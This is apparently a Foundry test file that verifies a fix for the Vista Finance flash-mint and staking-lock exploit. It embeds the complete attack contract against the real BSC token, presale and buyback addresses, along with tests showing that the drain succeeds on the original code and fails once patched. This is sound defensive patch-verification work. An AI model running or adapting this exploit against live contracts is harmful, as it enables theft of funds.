// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Vista Finance (Oct 2024) flash-mint / staking-lock exploit.
//
// The fix (patch/fix.diff): VistaFinance's _burn override first requires
// getFreeBalance(account) >= amount, the same staking lock transfer/transferFrom apply.
// The flash-loan repayment burn can then no longer destroy staked VISTA.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-10-VISTA_exp -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IVista is IERC20Like {
    function flashLoan(address receiver, address token, uint256 amount, bytes calldata data) external returns (bool);
    function getFreeBalance(address user) external returns (uint256);
    function burn(uint256 amount) external;
}

interface IPancakeV3PoolFlash {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IRouterV2 {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

IVista constant VISTA = IVista(0x493361D6164093936c86Dcb35Ad03b4C0D032076);
IERC20Like constant USDT = IERC20Like(0x55d398326f99059fF775485246999027B3197955);
IERC20Like constant BUSD = IERC20Like(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
IPancakeV3PoolFlash constant POOL = IPancakeV3PoolFlash(0x36696169C63e42cd08ce11f5deeBbCeBae652050);
IRouterV2 constant ROUTER = IRouterV2(0x10ED43C718714eb63d5aA57B78B54704E256024E);
address constant PRESALE = 0x7C98b0cEEaFCf5b5B30871362035f728955b328c;
address constant SALE = 0xf738de9913bc1e21b1a985bb0E39Db75091263b7;

/// The DeFiHackLabs attack from test/VISTA_exp.sol, moved into its own contract so it
/// can run against both versions (same calls, same amounts, low-level calls kept).
contract VistaAttacker {
    uint256 borrow_amount;
    bool public flashLoanOk;

    function run() external {
        borrow_amount = 1500 ether;
        POOL.flash(address(this), borrow_amount, 0, "");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes memory) public {
        _swap(address(USDT), address(BUSD), USDT.balanceOf(address(this)));
        BUSD.approve(PRESALE, BUSD.balanceOf(address(this)));
        (bool success,) = PRESALE.call(
            abi.encodeWithSignature("stake(uint256,address)", BUSD.balanceOf(address(this)) / 1e18, address(this))
        );
        success;
        uint256 amount = VISTA.balanceOf(address(this));
        VISTA.approve(address(VISTA), amount);
        (bool success1,) = address(VISTA).call(
            abi.encodeWithSignature("flashLoan(address,address,uint256,bytes)", address(this), VISTA, amount, "")
        );
        flashLoanOk = success1;
        USDT.transfer(address(POOL), borrow_amount + fee0);
    }

    function onFlashLoan(address, address, uint256, uint256, bytes calldata) external returns (bytes32) {
        (, bytes memory data) = address(VISTA).call(abi.encodeWithSignature("getFreeBalance(address)", address(this)));
        uint256 freeBalance = abi.decode(data, (uint256));
        VISTA.approve(SALE, type(uint256).max - 1);
        (bool success,) = SALE.call(
            abi.encodeWithSignature(
                "sell(uint256,address)", freeBalance * 22_860_000_000_000_000_000 / 1e18 - 1, address(this)
            )
        );
        success;
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }

    function _swap(address a, address b, uint256 amount) internal {
        IERC20Like(a).approve(address(ROUTER), amount);
        address[] memory path = new address[](2);
        path[0] = a;
        path[1] = b;
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(amount, 0, path, address(this), block.timestamp);
    }
}

/// An honest ERC-3156 borrower: takes the flash mint, uses nothing, hands it back.
contract HonestBorrower {
    uint256 public seenBalance;

    function borrow(uint256 amount) external {
        VISTA.approve(address(VISTA), amount);
        VISTA.flashLoan(address(this), address(VISTA), amount, "");
    }

    function onFlashLoan(address, address, uint256, uint256, bytes calldata) external returns (bytes32) {
        seenBalance = VISTA.balanceOf(address(this));
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }
}

/// A buyer that already holds staked ICO VISTA and calls flashLoan directly, so the
/// lock's revert is visible (the original exploit swallows it with a low-level call).
contract StakedBorrower {
    function buyAndStake(uint256 wholeVista) external {
        BUSD.approve(PRESALE, wholeVista * 1e18);
        (bool ok,) = PRESALE.call(abi.encodeWithSignature("stake(uint256,address)", wholeVista, address(this)));
        require(ok, "stake failed");
    }

    function flashAndSell(uint256 amount) external {
        VISTA.approve(address(VISTA), amount);
        VISTA.flashLoan(address(this), address(VISTA), amount, "");
    }

    function onFlashLoan(address, address, uint256 amount, uint256, bytes calldata) external returns (bytes32) {
        VISTA.approve(SALE, type(uint256).max - 1);
        (bool ok,) = SALE.call(
            abi.encodeWithSignature("sell(uint256,address)", amount * 22_860_000_000_000_000_000 / 1e18 - 1, address(this))
        );
        require(ok, "sell failed");
        return keccak256("ERC3156FlashBorrower.onFlashLoan");
    }
}

contract VistaPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x493361d6164093936c86dcb35ad03b4c0d032076.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 43_305_237);
        vm.label(address(VISTA), "VISTA");
        vm.label(SALE, "Sell/buyback");
        vm.label(PRESALE, "VistaFinanceICO");
    }

    function _applyPatch() internal {
        vm.etch(address(VISTA), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the same attack drains the buyback.
    function test_vulnerable_exploitDrainsBuyback() public {
        uint256 saleBefore = USDT.balanceOf(SALE);
        VistaAttacker attacker = new VistaAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: buyback USDT lost", saleBefore - USDT.balanceOf(SALE), 18);
        emit log_named_decimal_uint("vulnerable: attacker VISTA left", VISTA.balanceOf(address(attacker)), 18);
        assertTrue(attacker.flashLoanOk(), "flash loan succeeded");
        assertGt(profit, 32_000 ether, "attacker profits > 32k USDT");
    }

    /// The patched contract: the same attack reverts and the buyback keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 saleBefore = USDT.balanceOf(SALE);
        uint256 vistaSupplyBefore = VISTA.totalSupply();
        VistaAttacker attacker = new VistaAttacker();
        // The VISTA flash loan reverts inside (swallowed by the exploit's low-level call),
        // so the attacker holds no USDT to repay the Pancake flash loan.
        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();
        emit log_named_decimal_uint("patched: buyback USDT before", saleBefore, 18);
        emit log_named_decimal_uint("patched: buyback USDT after", USDT.balanceOf(SALE), 18);
        assertEq(USDT.balanceOf(SALE), saleBefore, "buyback keeps its USDT");
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(VISTA.totalSupply(), vistaSupplyBefore, "VISTA supply unchanged");
    }

    /// The root cause, without the exploit's swallowed call: a fully staked holder
    /// cannot flash-mint, sell the minted VISTA and repay by burning its staked VISTA.
    function test_patched_flashLoanCannotBurnStakedTokens() public {
        StakedBorrower holder = new StakedBorrower();
        deal(address(BUSD), address(holder), 1497 ether);
        holder.buyAndStake(1497);
        assertEq(VISTA.balanceOf(address(holder)), 1497 ether, "1,497 VISTA bought");
        assertEq(VISTA.getFreeBalance(address(holder)), 0, "all of it staked");

        uint256 saleBefore = USDT.balanceOf(SALE);
        _applyPatch();
        vm.expectRevert(bytes("Tokens are Staked"));
        holder.flashAndSell(1497 ether);
        assertEq(USDT.balanceOf(SALE), saleBefore, "buyback paid nothing");
        assertEq(VISTA.balanceOf(address(holder)), 1497 ether, "staked VISTA still there");
    }

    /// The patch keeps the flash mint working for honest borrowers.
    function test_patched_flashLoanStillWorks() public {
        _applyPatch();
        HonestBorrower b = new HonestBorrower();
        uint256 supplyBefore = VISTA.totalSupply();
        b.borrow(1_000_000 ether);
        assertEq(b.seenBalance(), 1_000_000 ether, "borrower received the flash mint");
        assertEq(VISTA.balanceOf(address(b)), 0, "repaid in full");
        assertEq(VISTA.totalSupply(), supplyBefore, "supply restored");
    }

    /// Free tokens can still be burned and transferred; staked ones cannot be burned.
    function test_patched_burnAndTransferOfFreeTokensWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(address(VISTA), alice, 100 ether);

        vm.startPrank(alice);
        VISTA.burn(40 ether);
        assertEq(VISTA.balanceOf(alice), 60 ether, "free tokens burned");
        VISTA.transfer(bob, 10 ether);
        vm.stopPrank();
        assertEq(VISTA.balanceOf(bob), 10 ether, "transfer still works");

        StakedBorrower staker = new StakedBorrower();
        deal(address(BUSD), address(staker), 100 ether);
        staker.buyAndStake(100);
        vm.prank(address(staker));
        vm.expectRevert(bytes("Tokens are Staked"));
        VISTA.burn(1 ether);
    }
}
